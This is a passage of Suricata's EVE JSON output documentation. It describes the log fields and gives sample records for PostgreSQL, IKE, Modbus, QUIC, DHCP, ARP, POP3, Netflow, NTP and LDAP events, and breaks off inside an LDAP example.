* "copy_done": string. Similar to ``command_completed`` but sent after the
  backend finishes sending a batch of ``CopyData`` messages
* "field_count": integer. The number of fields declared by a ``RowDescription``
  message
* "row_description_malformed": bool. True when the ``field_count`` declared by a
  ``RowDescription`` message disagreed with the message body delimited by its
  length field. The declared ``field_count`` is still logged, as seen on the
  wire
* "ssl_accepted": bool. With this event, the initial PGSQL SSL Handshake
  negotiation is complete in terms of tracking and logging. The session will be
  upgraded to use TLS encryption

Examples
~~~~~~~~

The two ``pgsql`` events in this example represent a rejected ``SSL handshake``
and a following connection request where the authentication method indicated by
the backend was ``md5``::

  {
    "timestamp": "2021-11-24T16:56:19.435242+0000",
    "flow_id": 1960113262002448,
    "pcap_cnt": 21,
    "event_type": "pgsql",
    "src_ip": "172.18.0.1",
    "src_port": 54408,
    "dest_ip": "172.18.0.2",
    "dest_port": 5432,
    "proto": "TCP",
    "pgsql": {
      "tx_id": 1,
      "request": {
        "message": "SSL Request"
      },
      "response": {
        "accepted": false
      }
    }
  }
  {
    "timestamp": "2021-11-24T16:56:19.436228+0000",
    "flow_id": 1960113262002448,
    "pcap_cnt": 25,
    "event_type": "pgsql",
    "src_ip": "172.18.0.1",
    "src_port": 54408,
    "dest_ip": "172.18.0.2",
    "dest_port": 5432,
    "proto": "TCP",
    "pgsql": {
      "tx_id": 2,
      "request": {
        "protocol_version": "3.0",
        "startup_parameters": {
          "user": "rules",
          "database": "rules",
          "optional_parameters": [
            {
              "application_name": "psql"
            },
            {
              "client_encoding": "UTF8"
            }
          ]
        }
      },
      "response": {
        "authentication_md5_password": "Z\\xdc\\xfdf"
      }
    }
  }

``AuthenticationOk``: a response indicating that the connection was successfully
established.::

  {
    "pgsql": {
      "tx_id": 3,
      "response": {
        "message": "authentication_ok",
        "parameter_status": [
          {
            "application_name": "psql"
          },
          {
            "client_encoding": "UTF8"
          },
          {
            "date_style": "ISO, MDY"
          },
          {
            "integer_datetimes": "on"
          },
          {
            "interval_style": "postgres"
          },
          {
            "is_superuser": "on"
          },
          {
            "server_encoding": "UTF8"
          },
          {
            "server_version": "13.6 (Debian 13.6-1.pgdg110+1)"
          },
          {
            "session_authorization": "rules"
          },
          {
            "standard_conforming_strings": "on"
          },
          {
            "time_zone": "Etc/UTC"
          }
        ],
        "process_id": 28954,
        "secret_key": 889887985
      }
    }
  }

.. note::
   In Suricata, the ``AuthenticationOk`` message is also where the backend's
   ``process_id`` and ``secret_key`` are logged. These must be sent by the
   frontend when it issues a ``CancelRequest`` message (seen below).

A ``CancelRequest`` message::

   {
      "timestamp": "2023-12-07T15:46:56.971150+0000",
      "flow_id": 775771889500133,
      "event_type": "pgsql",
      "src_ip": "100.88.2.140",
      "src_port": 39706,
      "dest_ip": "100.96.199.113",
      "dest_port": 5432,
      "proto": "TCP",
      "pkt_src": "stream (flow timeout)",
      "pgsql": {
        "tx_id": 1,
        "request": {
          "message": "cancel_request",
          "process_id": 28954,
          "secret_key": 889887985
        }
      }
   }

.. note::
   As the ``CancelRequest`` message is sent over a new connection, the way to
   correlate it with the proper frontend/flow from which it originates is by
   querying on ``process_id`` and ``secret_key`` seen in the
   ``AuthenticationOk`` event.

References:
  * `PostgreSQL protocol - Canceling Requests in Progress`_
  * `PostgreSQL message format - BackendKeyData`_

.. _PostgreSQL protocol - Canceling Requests in Progress: https://www.postgresql
   .org/docs/current/protocol-flow.html#PROTOCOL-FLOW-CANCELING-REQUESTS
.. _PostgreSQL message format - BackendKeyData: https://www.postgresql.org/docs
   /current/protocol-message-formats.html#PROTOCOL-MESSAGE-FORMATS-BACKENDKEYDATA

Field Reference
~~~~~~~~~~~~~~~

.. include:: ../../_generated/pgsql.rst

Event type: IKE
---------------

The parser implementations for IKEv1 and IKEv2 have a slightly different feature
set. They can be distinguished using the "version_major" field (which equals
either 1 or 2).
The unique properties are contained within a separate "ikev1" and "ikev2" sub-object.

Fields
~~~~~~

* "init_spi", "resp_spi": The Security Parameter Index (SPI) of the initiator and responder.
* "version_major": Major version of the ISAKMP header.
* "version_minor": Minor version of the ISAKMP header.
* "payload": List of payload types in the current packet.
* "exchange_type": Type of the exchange, as numeric values.
* "exchange_type_verbose": Type of the exchange, in human-readable form. Needs ``extended: yes`` set in the ``ike`` EVE output option.
* "alg_enc", "alg_hash", "alg_auth", "alg_dh", "alg_esn": Properties of the chosen security association by the server.
* "ikev1.encrypted_payloads": Set to ``true`` if the payloads in the packet are encrypted.
* "ikev1.doi": Value of the domain of interpretation (DOI).
* "ikev1.server.key_exchange_payload", "ikev1.client.key_exchange_payload": Public key exchange payloads of the server and client.
* "ikev1.server.key_exchange_payload_length", "ikev1.client.key_exchange_payload_length": Length of the public key exchange payload.
* "ikev1.server.nonce_payload", "ikev1.client.nonce_payload": Nonce payload of the server and client.
* "ikev1.server.nonce_payload_length", "ikev1.client.nonce_payload_length": Length of the nonce payload.
* "ikev1.client.client_proposals": List of the security associations proposed to the server.
* "ikev1.vendor_ids": List of the vendor IDs observed in the communication.
* "server_proposals": List of server proposals with parameters, if there are more than one. This is a non-standard case; this field is only present if such a situation was observed in the inspected traffic.



Examples
~~~~~~~~

Example of IKE logging:

::

  "ike": {
    "version_major": 1,
    "version_minor": 0,
    "init_spi": "8511617bfea2f172",
    "resp_spi": "c0fc6bae013de0f5",
    "message_id": 0,
    "exchange_type": 2,
    "exchange_type_verbose": "Identity Protection",
    "sa_life_type": "LifeTypeSeconds",
    "sa_life_type_raw": 1,
    "sa_life_duration": "Unknown",
    "sa_life_duration_raw": 900,
    "alg_enc": "EncAesCbc",
    "alg_enc_raw": 7,
    "alg_hash": "HashSha2_256",
    "alg_hash_raw": 4,
    "alg_auth": "AuthPreSharedKey",
    "alg_auth_raw": 1,
    "alg_dh": "GroupModp2048Bit",
    "alg_dh_raw": 14,
    "sa_key_length": "Unknown",
    "sa_key_length_raw": 256,
    "alg_esn": "NoESN",
    "payload": [
      "VendorID",
      "Transform",
      "Proposal",
      "SecurityAssociation"
    ],
    "ikev1": {
      "doi": 1,
      "encrypted_payloads": false,
      "client": {
        "key_exchange_payload": "0bf7907681a656aabed38fb1ba8918b10d707a8e635a...",
        "key_exchange_payload_length": 256,
        "nonce_payload": "1427d158fc1ed6bbbc1bd81e6b74960809c87d18af5f0abef14d5274ac232904",
        "nonce_payload_length": 32,
        "proposals": [
          {
            "sa_life_type": "LifeTypeSeconds",
            "sa_life_type_raw": 1,
            "sa_life_duration": "Unknown",
            "sa_life_duration_raw": 900,
            "alg_enc": "EncAesCbc",
            "alg_enc_raw": 7,
            "alg_hash": "HashSha2_256",
            "alg_hash_raw": 4,
            "alg_auth": "AuthPreSharedKey",
            "alg_auth_raw": 1,
            "alg_dh": "GroupModp2048Bit",
            "alg_dh_raw": 14,
            "sa_key_length": "Unknown",
            "sa_key_length_raw": 256
          }
        ]
      },
      "server": {
        "key_exchange_payload": "1e43be52b088ec840ff81865074b6d459b5ca7813b46...",
        "key_exchange_payload_length": 256,
        "nonce_payload": "04d78293ead007bc1a0f0c6c821a3515286a935af12ca50e08905b15d6c8fcd4",
        "nonce_payload_length": 32
      },
      "vendor_ids": [
        "4048b7d56ebce88525e7de7f00d6c2d3",
        "4a131c81070358455c5728f20e95452f",
        "afcad71368a1f1c96b8696fc77570100",
        "7d9419a65310ca6f2c179d9215529d56",
        "cd60464335df21f87cfdb2fc68b6a448",
        "90cb80913ebb696e086381b5ec427b1f"
      ]
    },
  }

IKE JSON log example
~~~~~~~~~~~~~~~~~~~~

All Suricata events (except ARP) have a unique ``flow_id`` value by
default. It allows the events from the same session or flow stream to be
correlated (see :ref:`flow_id <eve-format-flow-id>`).

Here is an example of ``"event_type":"ike"``.
This event type will be produced by Suricata regardless if there are
any alerts generated or not.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"ike"</code> example</summary>

.. code-block:: json

   {
     "timestamp": "2025-05-26T06:28:47.143623+0200",
     "flow_id": 2024231160461756,
     "pcap_cnt": 24866135,
     "event_type": "ike",
     "src_ip": "9.234.8.54",
     "src_port": 55410,
     "dest_ip": "203.161.44.208",
     "dest_port": 500,
     "proto": "UDP",
     "ip_v": 4,
     "pkt_src": "wire/pcap",
     "community_id": "1:4Vg4aTwB3fKof0vIBN0XQ3ZhFk4=",
     "ike": {
       "_v": 2,
       "version_major": 1,
       "version_minor": 0,
       "init_spi": "8a0833df826d9043",
       "resp_spi": "0000000000000000",
       "message_id": 0,
       "exchange_type": 4,
       "payload": [
         "Nonce",
         "KeyExchange",
         "Identification",
         "Transform",
         "SecurityAssociation",
         "Proposal"
       ],
       "ikev1": {
         "doi": 1,
         "encrypted_payloads": false,
         "client": {
           "key_exchange_payload": "7e1d3396809e5548c9b8f4f1bb32055406d244db9b3ae0aeffe0e242ee0cbcfa8bd356eaed040c781e493d3a379ad96d23ded8bcc3cbc1dcaeae8270e5c61dcdd0d63e21b4bc706b39a27c7168d2b7338d78a2afeae497ba0f4633afdb9d6610a7eecc93f15fea1c2cce4c7591ce818a76440984a65ace37f57e2f48e70c2f4b",
           "key_exchange_payload_length": 128,
           "nonce_payload": "52ebf331259ae67f969e5204c9d8d65abb7a422c",
           "nonce_payload_length": 20,
           "proposals": [
             {
               "key": "alg_enc",
               "value": "EncTripleDesCbc",
               "raw": 5
             },
             {
               "key": "alg_hash",
               "value": "HashSha",
               "raw": 2
             },
             {
               "key": "alg_auth",
               "value": "AuthPreSharedKey",
               "raw": 1
             },
             {
               "key": "alg_dh",
               "value": "GroupAlternate1024BitModpGroup",
               "raw": 2
             },
             {
               "key": "sa_life_type",
               "value": "LifeTypeSeconds",
               "raw": 1
             },
             {
               "key": "sa_life_duration",
               "value": "Unknown",
               "raw": 28800
             },
             {
               "key": "alg_enc",
               "value": "EncTripleDesCbc",
               "raw": 5
             },
             {
               "key": "alg_hash",
               "value": "HashMd5",
               "raw": 1
             },
             {
               "key": "alg_auth",
               "value": "AuthPreSharedKey",
               "raw": 1
             },
             {
               "key": "alg_dh",
               "value": "GroupAlternate1024BitModpGroup",
               "raw": 2
             },
             {
               "key": "sa_life_type",
               "value": "LifeTypeSeconds",
               "raw": 1
             },
             {
               "key": "sa_life_duration",
               "value": "Unknown",
               "raw": 28800
             },
             {
               "key": "alg_enc",
               "value": "EncDesCbc",
               "raw": 1
             },
             {
               "key": "alg_hash",
               "value": "HashSha",
               "raw": 2
             },
             {
               "key": "alg_auth",
               "value": "AuthPreSharedKey",
               "raw": 1
             },
             {
               "key": "alg_dh",
               "value": "GroupAlternate1024BitModpGroup",
               "raw": 2
             },
             {
               "key": "sa_life_type",
               "value": "LifeTypeSeconds",
               "raw": 1
             },
             {
               "key": "sa_life_duration",
               "value": "Unknown",
               "raw": 28800
             },
             {
               "key": "alg_enc",
               "value": "EncDesCbc",
               "raw": 1
             },
             {
               "key": "alg_hash",
               "value": "HashMd5",
               "raw": 1
             },
             {
               "key": "alg_auth",
               "value": "AuthPreSharedKey",
               "raw": 1
             },
             {
               "key": "alg_dh",
               "value": "GroupAlternate1024BitModpGroup",
               "raw": 2
             },
             {
               "key": "sa_life_type",
               "value": "LifeTypeSeconds",
               "raw": 1
             },
             {
               "key": "sa_life_duration",
               "value": "Unknown",
               "raw": 28800
             }
           ]
         }
       }
     }
   }

.. raw:: html

   </details>

Event type: Modbus
------------------

Common fields
~~~~~~~~~~~~~

* "id": The unique transaction number given by Suricata

Request/Response fields
~~~~~~~~~~~~~~~~~~~~~~~

* "transaction_id": The transaction id found in the packet
* "protocol_id": The modbus version
* "unit_id": ID of the remote server to interact with
* "function_raw": Raw value of the function code byte
* "function_code": Associated name of the raw function value
* "access_type": Type of access requested by the function
* "category": The function code's category
* "error_flags": Errors found in the data while parsing

Exception fields
~~~~~~~~~~~~~~~~

* "raw": Raw value of the exception code byte
* "code": Associated name of the raw exception value

Diagnostic fields
~~~~~~~~~~~~~~~~~

* "raw": Raw value of the subfunction code bytes
* "code": Associated name of the raw subfunction value
* "data": Bytes following the subfunction code

MEI fields
~~~~~~~~~~

* "raw": Raw value of the mei function code bytes
* "code": Associated name of the raw mei function value
* "data": Bytes following the mei function code

Read Request fields
~~~~~~~~~~~~~~~~~~~

* "address": Starting address to read from
* "quantity": Amount to read

Read Response fields
~~~~~~~~~~~~~~~~~~~~

* "data": Data that was read

Multiple Write Request fields
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

* "address": Starting address to write to
* "quantity": Amount to write
* "data": Data to write

Mask Write fields
~~~~~~~~~~~~~~~~~

* "address": Starting address of content modification
* "and_mask": And mask to modify content with
* "or_mask": Or mask to modify content with

Other Write fields
~~~~~~~~~~~~~~~~~~

* "address": Starting address to write to
* "data": Data to write

Generic Data fields
~~~~~~~~~~~~~~~~~~~

* "data": Data following the function code

Example
~~~~~~~

Example of Modbus logging of a request and response:

::

  "modbus": {
    "id": 1,
    "request": {
      "transaction_id": 0,
      "protocol_id": 0,
      "unit_id": 0,
      "function_raw": 1,
      "function_code": "RdCoils",
      "access_type": "READ | COILS",
      "category": "PUBLIC_ASSIGNED",
      "error_flags": "NONE",
    },
    "response": {
      "transaction_id": 0,
      "protocol_id": 0,
      "unit_id": 0,
      "function_raw": 1,
      "function_code": "RdCoils",
      "access_type": "READ | COILS",
      "category": "PUBLIC_ASSIGNED",
      "error_flags": "DATA_VALUE",
    },
  }

Event type: QUIC
-----------------

Fields
~~~~~~

* "version": Version of the QUIC packet if contained in the packet, 0 if not
* "cyu": List of found CYUs in the packet
* "cyu[].hash": CYU hash
* "cyu[].string": CYU string
* "ja3": The JA3 fingerprint consisting of both a JA3 hash and a JA3 string
* "ja3s": The JA3S fingerprint consisting of both a JA3 hash and a JA3 string
* "ja4": The JA4 client fingerprint for QUIC

Examples
~~~~~~~~

Example of QUIC logging with CYU, JA3 and JA4 hashes (note that the JA4 hash is only an example to illustrate the format and does not correlate with the others):

::


  "quic": {
    "version": 1362113590,
    "cyu": [
        {
            "hash": "7b3ceb1adc974ad360cfa634e8d0a730",
            "string": "46,PAD-SNI-STK-SNO-VER-CCS-NONC-AEAD-UAID-SCID-TCID-PDMD-SMHL-ICSL-NONP-PUBS-MIDS-SCLS-KEXS-XLCT-CSCT-COPT-CCRT-IRTT-CFCW-SFCW"
        }
    ],
    "ja3": {
        "hash": "324f8c50e267adba4b5dd06c964faf67",
        "string": "771,4865-4866-4867,51-43-13-27-17513-16-45-0-10-57,29-23-24,"
    },
    "ja4": "q13d0310h3_55b375c5d22e_cd85d2d88918"
  }

Output Reference
~~~~~~~~~~~~~~~~

.. include:: ../../_generated/quic.rst

QUIC JSON log example
~~~~~~~~~~~~~~~~~~~~~

All Suricata events (except ARP) have a unique ``flow_id`` value by
default. It allows the events from the same session or flow stream to be
correlated (see :ref:`flow_id <eve-format-flow-id>`).

Here is an example of ``"event_type":"quic"``.
This event type will be produced by Suricata regardless if there are
any alerts generated or not.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"quic"</code> example</summary>

.. code-block:: json

   {
     "timestamp": "2021-02-19T21:36:17.176804+0100",
     "flow_id": 477895725690835,
     "pcap_cnt": 11351820,
     "event_type": "quic",
     "src_ip": "10.2.19.101",
     "src_port": 61406,
     "dest_ip": "172.217.30.14",
     "dest_port": 443,
     "proto": "UDP",
     "ip_v": 4,
     "pkt_src": "wire/pcap",
     "community_id": "1:IdHtnOI73nrT3xwKsVjqTBN16vQ=",
     "quic": {
       "version": "ff00001d",
       "sni": "play.google.com",
       "ja3": {
         "hash": "92e76078d514999cd950474995dab2b5",
         "string": "771,4865-4866-4867,0-10-16-13-51-45-43-65445,29-23-24,"
       },
       "ja4": "q13d0308h9_55b375c5d22e_e7bc1e4f333e",
       "extensions": [
         {
           "name": "server_name",
           "type": 0,
           "values": [
             "play.google.com"
           ]
         },
         {
           "name": "supported_groups",
           "type": 10
         },
         {
           "name": "alpn",
           "type": 16,
           "values": [
             "h3-29"
           ]
         },
         {
           "name": "signature_algorithms",
           "type": 13,
           "values": [
             "1027",
             "2052",
             "1025",
             "1283",
             "2053",
             "1281",
             "2054",
             "1537",
             "513"
           ]
         },
         {
           "name": "key_share",
           "type": 51
         },
         {
           "name": "psk_key_exchange_modes",
           "type": 45
         },
         {
           "name": "supported_versions",
           "type": 43,
           "values": [
             "Tls13"
           ]
         },
         {
           "type": 65445
         }
       ]
     }
   }

.. raw:: html

   </details>

Event type: DHCP
-----------------

The default DHCP logging level only logs enough information to map a
MAC address to an IP address. Enable extended mode to log all DHCP
message types in full detail.

When a DHCP message carries the Option Overload entry (option 52,
RFC 2132), the BOOTP ``sname`` and ``file`` header fields are used as
extra option storage. Suricata parses any options found in those
continuation areas alongside the standard options block, so values
carried in either area show up in the same EVE fields below.

Fields
~~~~~~

* "type": message type (e.g. request, reply)
* "id": DHCP transaction id
* "client_mac": client MAC address
* "assigned_ip": IP address given by DHCP server
* "client_ip": client IP address
* "dhcp_type": DHCP message type
* "client_id": DHCP client identifier
* "hostname": DHCP client host name
* "params": DHCP parameter request list
* "requested_ip": DHCP client requesting specific IP address
* "relay_ip": BOOTP relay agent IP address
* "next_server_ip": BOOTP next IP address to use for booting process
* "subnet_mask": subnet mask to use with client IP address
* "routers": IP address(es) to be used as default gateways on DHCP client
* "lease_time": Duration of IP address assignment to client
* "renewal_time": Time in seconds since client began IP address request or renewal process
* "rebinding_time": Time in seconds before the client begins to renew its IP address lease
* "dns_servers": IP address(es) of servers the client will use for DNS queries

Examples
~~~~~~~~

Example of DHCP log entry (default logging level):

::

  "dhcp": {
    "type":"reply",
    "id":755466399,
    "client_mac":"54:ee:75:51:e0:66",
    "assigned_ip":"100.78.202.125",
    "dhcp_type":"ack",
    "renewal_time":21600,
    "client_id":"54:ee:75:51:e0:66"
  }

Example of DHCP log entry (extended logging enabled):

::

  "dhcp": {
    "type":"reply",
    "id":2787908432,
    "client_mac":"54:ee:75:51:e0:66",
    "assigned_ip":"192.168.1.120",
    "client_ip":"0.0.0.0",
    "relay_ip":"192.168.1.1",
    "next_server_ip":"0.0.0.0",
    "dhcp_type":"offer",
    "subnet_mask":"255.255.255.0",
    "routers":["192.168.1.100"],
    "hostname":"test",
    "lease_time":86400,
    "renewal_time":21600,
    "rebinding_time":43200,
    "client_id":"54:ee:75:51:e0:66",
    "dns_servers":["192.168.1.50","192.168.1.49"]
  }

DHCP JSON log example
~~~~~~~~~~~~~~~~~~~~~

All Suricata events (except ARP) have a unique ``flow_id`` value by
default. It allows the events from the same session or flow stream to be
correlated (see :ref:`flow_id <eve-format-flow-id>`).

Here is an example of ``"event_type":"dhcp"``.
This event type will be produced by Suricata regardless if there are
any alerts generated or not.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"dhcp"</code> example</summary>

.. code-block:: json

   {
     "timestamp": "2019-06-28T20:40:00.132387+0200",
     "flow_id": 5651884925153,
     "pcap_cnt": 6051624,
     "event_type": "dhcp",
     "src_ip": "10.6.28.1",
     "src_port": 67,
     "dest_ip": "10.6.28.101",
     "dest_port": 68,
     "proto": "UDP",
     "ip_v": 4,
     "pkt_src": "wire/pcap",
     "community_id": "1:r5f55mq6cxko+Px/yLkRVS79xmc=",
     "dhcp": {
       "type": "reply",
       "id": 2586603703,
       "client_mac": "00:08:02:1c:47:ae",
       "assigned_ip": "10.6.28.101",
       "client_ip": "0.0.0.0",
       "relay_ip": "0.0.0.0",
       "next_server_ip": "0.0.0.0",
       "dhcp_type": "ack",
       "subnet_mask": "255.255.255.0",
       "routers": [
         "10.6.28.1"
       ],
       "dns_servers": [
         "10.6.28.1"
       ],
       "renewal_time": 300,
       "rebinding_time": 453600,
       "lease_time": 604800
     }
   }

.. raw:: html

   </details>

Event type: ARP
---------------

Fields
~~~~~~

* "hw_type": network link protocol type
* "proto_type": internetwork protocol for which the request is intended
* "opcode": operation that the sender is performing (e.g. request, response)
* "src_mac": source MAC address
* "src_ip": source IP address
* "dest_mac": destination MAC address
* "dest_ip": destination IP address

Examples
~~~~~~~~

Example of ARP logging: request and response

::

  "arp": {
    "hw_type": "ethernet",
    "proto_type": "ipv4",
    "opcode": "request",
    "src_mac": "00:1a:6b:6c:0c:cc",
    "src_ip": "10.10.10.2",
    "dest_mac": "00:00:00:00:00:00",
    "dest_ip": "10.10.10.1"
  }

::

  "arp": {
    "hw_type": "ethernet",
    "proto_type": "ipv4",
    "opcode": "reply",
    "src_mac": "00:1a:6b:6c:0c:cc",
    "src_ip": "10.10.10.2",
    "dest_mac": "00:1d:09:f0:92:ab",
    "dest_ip": "10.10.10.1"
  }

ARP JSON log example
~~~~~~~~~~~~~~~~~~~~

All Suricata events (except ARP) have a unique ``flow_id`` value by
default. It allows the events from the same session or flow stream to be
correlated (see :ref:`flow_id <eve-format-flow-id>`).

Here is an example of ``"event_type":"arp"``.
This event type will be produced by Suricata regardless if there are
any alerts generated or not.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"arp"</code> example</summary>

.. code-block:: json

   {
     "timestamp": "2023-10-04T15:42:48.687212+0200",
     "pcap_cnt": 20275051,
     "event_type": "arp",
     "pkt_src": "wire/pcap",
     "arp": {
       "hw_type": "ethernet",
       "proto_type": "ipv4",
       "opcode": "reply",
       "src_mac": "2e:8e:a3:72:b9:65",
       "src_ip": "10.1.2.5",
       "dest_mac": "00:26:b9:11:59:6e",
       "dest_ip": "10.1.2.2"
     }
   }

.. raw:: html

   </details>

Event type: POP3
----------------

Fields
~~~~~~

- "request" (optional): a request sent by the pop3 client
   * "request.command" (string): a pop3 command, for example "USER" or
     "STAT", if unknown but valid `UnknownCommand` event will be set
   * "request.args" (array of strings): pop3 command arguments, if
     incorrect number for command `IncorrectArgumentCount` event will be set
- "response" (optional): a response sent by the pop3 server
   * "response.success" (boolean): whether the response is successful, ie. +OK
   * "response.status" (string): the response status, one of "OK" or "ERR"
   * "response.header" (string): the content of the first line of the response
   * "response.data" (array of strings): the response data, which may contain multiple lines

Example of POP3 logging:

::

  "pop3": {
      "request": {
          "command": "USER",
          "args": ["user@example.com"],
      },
      "response": {
          "success": true,
          "status": "OK",
          "header": "+OK password required for \"user@example.com\"",
          "data": []
      }
   }

POP3 JSON log example
~~~~~~~~~~~~~~~~~~~~~

All Suricata events (except ARP) have a unique ``flow_id`` value by
default. It allows the events from the same session or flow stream to be
correlated (see :ref:`flow_id <eve-format-flow-id>`).

Here is an example of ``"event_type":"pop3"``.
This event type will be produced by Suricata regardless if there are
any alerts generated or not.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"pop3"</code> example</summary>

.. code-block:: json

   {
     "timestamp": "2020-04-20T23:14:22.115652+0200",
     "flow_id": 1860520883312375,
     "pcap_cnt": 9526927,
     "event_type": "pop3",
     "src_ip": "10.4.20.103",
     "src_port": 49860,
     "dest_ip": "74.208.5.11",
     "dest_port": 110,
     "proto": "TCP",
     "ip_v": 4,
     "pkt_src": "wire/pcap",
     "community_id": "1:MwCPJbFvQdOvCTq7LOvOYafvCmA=",
     "pop3": {
       "request": {
         "command": "TOP",
         "args": [
           "13",
           "0"
         ]
       },
       "response": {
         "success": true,
         "status": "OK",
         "header": "",
         "data": [
           "Return-Path: <>",
           "Delivery-Date: Sat, 20 Jun 2015 05:07:30 -0500",
           "Received: from spamreport by localhost id 0M6DC2-1Yw0M43icE-00xXRd for",
           "\tmoises.nunez@ingenierianumar.com (mailbox m80889872-114015327);",
           "\tSat, 20 Jun 2015 05:07:30 -0500",
           "From: Spam Report <noreply@1and1.com>",
           "Subject: Subject: Daily report mailbox moises.nunez@ingenierianumar.com folder",
           "\tSpam",
           "Date: Sat, 20 Jun 2015 05:07:30 -0500",
           "To: <moises.nunez@ingenierianumar.com>",
           "Message-Id: <0M6DC2-1Yw0M43icE-00xXRd@spamreport.1and1.com>",
           "Envelope-To: moises.nunez@ingenierianumar.com",
           "MIME-Version: 1.0",
           "Content-Type: text/plain; charset=\"ascii\"",
           "Content-Transfer-Encoding: quoted-printable",
           ""
         ]
       }
     }
   }

.. raw:: html

   </details>

Event type: Netflow
-------------------

Fields
~~~~~~

* "age": duration of the flow (measured from timestamp of last packet and first packet)
* "bytes": total number of bytes to client
* "end": date of the end of the flow
* "max_ttl": maximum observed Time-To-Live (TTL) value
* "min_ttl": minimum observed TTL value
* "pkts": total number of packets to client
* "start": date of start of the flow
* "tx_cnt": number of transactions seen in the flow (only present if flow has an application layer)

Example ::

 "netflow": {
    "pkts": 1,
    "bytes": 160,
    "start": "2013-02-26T17:02:42.907340-0500",
    "end": "2013-02-26T17:02:42.907340-0500",
    "age": 0,
    "min_ttl": 1,
    "max_ttl": 1
  }

Netflow JSON log example
~~~~~~~~~~~~~~~~~~~~~~~~

All Suricata events (except ARP) have a unique ``flow_id`` value by
default. It allows the events from the same session or flow stream to be
correlated (see :ref:`flow_id <eve-format-flow-id>`).

Here is an example of ``"event_type":"netflow"``.
This event type will be produced by Suricata regardless if there are
any alerts generated or not.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"netflow"</code> example</summary>

.. code-block:: json

   {
     "timestamp": "2022-06-28T18:15:14.691628+0200",
     "flow_id": 1176365764873560,
     "event_type": "netflow",
     "src_ip": "10.6.21.10",
     "src_port": 54597,
     "dest_ip": "103.208.86.72",
     "dest_port": 443,
     "proto": "TCP",
     "app_proto": "tls",
     "netflow": {
       "pkts": 8,
       "bytes": 942,
       "start": "2022-06-28T18:16:20.339429+0200",
       "end": "2022-06-28T18:16:21.986350+0200",
       "age": 1,
       "min_ttl": 128,
       "max_ttl": 128,
       "tx_cnt": 1
     },
     "tcp": {
       "tcp_flags": "df",
       "syn": true,
       "fin": true,
       "rst": true,
       "psh": true,
       "ack": true,
       "ecn": true,
       "cwr": true
     },
     "metadata": {
       "flowbits": [
         "ET.TorIP"
       ]
     },
     "community_id": "1:KaiZkFFYfEra5YvMyHBAilMWHQU="
   }

.. raw:: html

   </details>

.. _eve-format-ntp:

Event type: NTP
---------------

NTP JSON log example
~~~~~~~~~~~~~~~~~~~~

All Suricata events (except ARP) have a unique ``flow_id`` value by
default. It allows the events from the same session or flow stream to be
correlated (see :ref:`flow_id <eve-format-flow-id>`).

Here is an example of ``"event_type":"ntp"``.
This event type will be produced by Suricata regardless if there are
any alerts generated or not.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"ntp"</code> example</summary>

.. code-block:: json

   {
     "timestamp": "2021-06-04T12:48:08.527518+0200",
     "flow_id": 6974715749700,
     "pcap_cnt": 12184910,
     "event_type": "ntp",
     "src_ip": "10.6.2.6",
     "src_port": 123,
     "dest_ip": "10.6.2.101",
     "dest_port": 123,
     "proto": "UDP",
     "ip_v": 4,
     "pkt_src": "wire/pcap",
     "community_id": "1:xVaAwpcvk1LBC00A9prFa9RwUfg=",
     "ntp": {
       "version": 3,
       "mode": 4,
       "stratum": 1,
       "reference_id": "4c:4f:43:4c"
     }
   }

.. raw:: html

   </details>

.. _eve-format-ldap:

Event type: LDAP
----------------

LDAP JSON log example
~~~~~~~~~~~~~~~~~~~~~

All Suricata events (except ARP) have a unique ``flow_id`` value by
default. It allows the events from the same session or flow stream to be
correlated (see :ref:`flow_id <eve-format-flow-id>`).

Here is an example of ``"event_type":"ldap"``.
This event type will be produced by Suricata regardless if there are
any alerts generated or not.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"ldap"</code> example</summary>

.. code-block:: json

   {
     "timestamp": "2018-09-21T19:25:23.348624+0200",
     "flow_id": 931323226001946,
     "pcap_cnt": 4112309,
     "event_type": "ldap",
     "src_ip": "192.168.1.216",
     "src_port": 59445,
     "dest_ip": "192.168.1.5",
     "dest_port": 389,
     "proto": "TCP",
     "ip_v": 4,
     "pkt_src": "wire/pcap",
     "community_id": "1:hdPCTZMNfmHm8cQlAx60pk0Z9PY=",
     "ldap": {
       "request": {
         "message_id": 4,
         "operation": "search_request",
         "search_request": {
           "base_object": "",
           "scope": 0,
           "deref_alias": 0,
           "size_limit": 0,
           "time_limit": 120,
           "types_only": false,
           "filter": {
             "type": "present",
             "value": "objectclass"
           },
           "attributes": [
             "subschemaSubentry",
             "dsServiceName",
             "namingContexts",
             "defaultNamingContext",
             "schemaNamingContext",
             "configurationNamingContext",
             "rootDomainNamingContext",
             "supportedControl",
             "supportedLDAPVersion",
             "supportedLDAPPolicies",
             "supportedSASLMechanisms",
             "dnsHostName",
             "ldapServiceName",
             "serverName",
             "supportedCapabilities"
           ]
         }
       },
       "responses": [
         {
           "operation": "search_result_entry",
           "search_result_entry": {
             "base_object": "",
             "attributes": [
               {
                 "type": "subschemaSubentry",
                 "values": [
                   "CN=Aggregate,CN=Schema,CN=Configuration,DC=trademe,DC=net"
                 ]
               },
               {
                 "type": "dsServiceName",
                 "values": [
                   "CN=NTDS Settings,CN=TRADEME-DC,CN=Servers,CN=Default-First-Site-Name,CN=Sites,CN=Configuration,DC=trademe,DC=net"
                 ]
               },
               {
                 "type": "namingContexts",
                 "values": [
                   "DC=trademe,DC=net",
                   "CN=Configuration,DC=trademe,DC=net",
                   "CN=Schema,CN=Configuration,DC=trademe,DC=net",
                   "DC=DomainDnsZones,DC=trademe,DC=net",
                   "DC=ForestDnsZones,DC=trademe,DC=net"
                 ]
               },
               {
                 "type": "defaultNamingContext",
                 "values": [
                   "DC=trademe,DC=net"
                 ]
               },
               {
                 "type": "schemaNamingContext",
                 "values": [
                   "CN=Schema,CN=Configuration,DC=trademe,DC=net"
                 ]
               },
               {
                 "type": "configurationNamingContext",
                 "values": [
                   "CN=Configuration,DC=trademe,DC=net"
                 ]
               },
               {
                 "type": "rootDomainNamingContext",
                 "values": [
                   "DC=trademe,DC=net"
                 ]
               },
               {
                 "type": "supportedControl",
                 "values": [
                   "1.2.840.113556.1.4.319",
                   "1.2.840.113556.1.4.801",
